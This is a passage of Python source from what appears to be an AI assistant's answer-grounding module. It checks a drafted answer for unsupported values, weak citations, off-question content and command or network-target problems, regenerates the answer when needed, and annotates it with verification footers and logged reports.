    def _fails(uns: list, ct: Optional[dict], off_: bool = False,
               shape_: Optional[list] = None, ingress_: Optional[list] = None, prereq_: Optional[list] = None) -> bool:
        return bool(uns) or _citation_weak(ct) or off_ or bool(shape_) or bool(ingress_) or bool(prereq_)

    _q = (need.subject if (need is not None and need.kind == "question") else "") or ""
    if _fails(unsupported, cite, off, shape, ingress, prereq) and regenerate is not None \
            and settings.assist_answer_verification_regenerate:
        logger.info(
            "assist_answer_grounding_regen node_key=%s label=%s unsupported=%r "
            "cite_score=%s off_question=%s command_shape=%d ingress=%d", node_key, label,
            [u["value"] for u in unsupported][:6],
            (cite or {}).get("score"), off, len(shape), len(ingress))
        from app.utils.progress import progress_or_note
        progress_or_note(progress)(grounding_rewrite_line(
            unsupported=unsupported, weak_citations=_citation_weak(cite), off_question=off,
            shape=shape, ingress=ingress, prereq=prereq))   # §17.2201 — the re-draft says why
        try:
            candidate = (await regenerate(grounding_notice(
                unsupported, cite, off_question=_q if off else None,
                shape=shape) + ingress_notice(ingress, topology or {}) + prerequisite_notice(prereq, prerequisite_env)) or "").strip()
        except Exception as exc:
            logger.warning("assist_answer_grounding_regen_failed: %s", exc)
            candidate = ""
        if candidate:
            candidate = strip_verifier_footers(candidate)  # §17.1037d
            c_uns = run_gate("unsourced_values", unsupported_specifics, candidate, corpus, trusted=trusted,
                             flagged=flagged, sourced=sourced, owned=owned_hosts, code=code, default=[])
            c_cite = None if code else await run_gate_async("citation_backing", citation_report, candidate, sources,
                                                            default=None)
            c_off = not run_gate("addresses_question", addresses_question, candidate, need, default=True)
            c_shape = run_gate("command_shape", command_shape_issues, candidate, default=[])
            c_ingress = run_gate("ingress_target", ingress_issues, candidate, topology, focus=focus, default=[])
            c_prereq = run_gate("ingress_prerequisite", prerequisite_issues, candidate, prerequisite_env, focus=focus, default=[])
            # §17.1175 — clauses 2-5 fire when the candidate cleared a STRUCTURAL
            # failure (prereq / ingress / off-question / command-shape) and none
            # of them looked at `c_uns`, so a draft with 0 unsupported values
            # could be replaced by one with 5 fabricated IPs and
            # report["regenerated"] would read True. The docstring already said
            # the candidate wins only when it is "clean, or strictly better
            # (fewer unsupported values)"; `no_new_values` is that sentence.
            no_new_values = len(c_uns) <= len(unsupported)
            better = (not _fails(c_uns, c_cite, c_off, c_shape, c_ingress, c_prereq)) or (
                no_new_values and not c_prereq and prereq and not c_off and not c_shape and not c_ingress) or (
                no_new_values and not c_ingress and ingress and not c_off and not c_shape and not c_prereq) or (
                no_new_values and not c_off and off and not c_shape and not c_ingress and not c_prereq) or (
                no_new_values and not c_shape and shape and not c_off and not c_ingress and not c_prereq) or (
                not c_off and not c_shape and not c_ingress and not c_prereq and len(c_uns) < len(unsupported) and not (
                    _citation_weak(c_cite) and not _citation_weak(cite)))
            if better:
                answer, unsupported, cite, off, shape, ingress, prereq = candidate, c_uns, c_cite, c_off, c_shape, c_ingress, c_prereq
                report["regenerated"] = True

    # §17.1034 — the plan-only tier: credited by the corpus (task text, digest,
    # recaps) but by NOTHING the operator has confirmed — not the sources, not
    # their message, not their ledger. Not wrong, so no regeneration; noted.
    # §17.1175 — through the registry like its six siblings. These four were
    # bare, so a crash in the plan-only tier, the interface check or the
    # sourced-now scan propagated into the operator's turn instead of being
    # logged as assist_gate_crashed, counted, and shown on /health — which is
    # the entire point of [[feedback_failsafes_are_a_registry]].
    _unconfirmed = run_gate("plan_only_values", unsupported_specifics, answer, confirmed or "",
                            trusted=trusted, flagged=flagged, sourced=sourced,
                            owned=owned_hosts, code=code, default=[])
    _uns_vals = {u["value"].lower() for u in unsupported}
    plan_only = [u for u in _unconfirmed if u["value"].lower() not in _uns_vals]
    # §17.1036 — interface specifics with no documentation behind them.
    _authority = run_gate("source_authority", max_source_authority, sources, default=0.0)
    unsourced_iface = bool(
        need is not None and need.kind == "question"
        and run_gate("interface_specifics", interface_specifics_present, answer, default=False)
        and _authority < _DOC_AUTHORITY)
    if unsourced_iface:
        logger.info("assist_answer_unsourced_interface node_key=%s label=%s max_authority=%.2f",
                    node_key, label, _authority)
    web_only = run_gate("web_only_values", web_only_specifics, answer, sources, nonweb=_nonweb,
                        owned=owned_hosts, default=[])
    if web_only:
        logger.info("assist_answer_web_only node_key=%s label=%s values=%r",
                    node_key, label, [w["value"] for w in web_only][:6])
    if _fails(unsupported, cite, off, shape, ingress, prereq) or plan_only or unsourced_iface or web_only:
        footer = grounding_footer(
            unsupported, cite, off_question=_q if off else None, shape=shape,
            plan_only=plan_only, unsourced_interface=unsourced_iface, web_only=web_only,
            interface_hosts=(run_gate("interface_path_hosts", interface_path_hosts, answer, sources, default=[])
                             if unsourced_iface else None)) + ingress_footer(ingress, topology or {}) + prerequisite_footer(prereq)
        report["footer"] = footer
        if annotate:
            answer = answer.rstrip() + footer
        # §17.1175 — `annotated` means the TEXT was annotated. On the executor
        # path (annotate=False, §17.1039) it used to read True while the footer
        # was returned in report["footer"] and the text left alone.
        report["annotated"] = bool(annotate and _fails(unsupported, cite, off, shape, ingress, prereq))
    report["ingress"] = ingress
    report["prerequisite"] = prereq
    report["unsourced_interface"] = unsourced_iface
    report["off_question"] = off
    report["command_shape"] = shape
    report["plan_only"] = plan_only
    report["unsupported"] = unsupported
    report["citation"] = cite
    # §17.1030 — what THIS turn's sources confirmed, for the session ledger.
    # Computed on the final text, excluding anything still flagged.
    # §17.2163 — nor anything only a web page said: it must not graduate to "sourced".
    _still = {u["value"].lower() for u in unsupported} | {w["value"].lower() for w in web_only}
    report["web_only"] = web_only
    report["sourced_now"] = [it for it in run_gate("sourced_now", sourced_now, answer, sources, default=[])
                             if it["value"].lower() not in _still]
    logger.info(
        "assist_answer_grounding node_key=%s label=%s kind=%s unsupported=%d "
        "cite_score=%s regenerated=%s annotated=%s values=%r sourced_now=%r off_question=%s "
        "command_shape=%r",
        node_key, label, getattr(need, "kind", "?"), len(unsupported),
        (cite or {}).get("score"), report["regenerated"], report["annotated"],
        [u["value"] for u in unsupported][:6],
        [it["value"] for it in report["sourced_now"]][:6], report["off_question"],
        [s["command"] for s in shape][:4])
    if report["plan_only"]:
        logger.info("assist_answer_plan_only node_key=%s label=%s values=%r",
                    node_key, label, [u["value"] for u in report["plan_only"]][:6])
    return answer, report
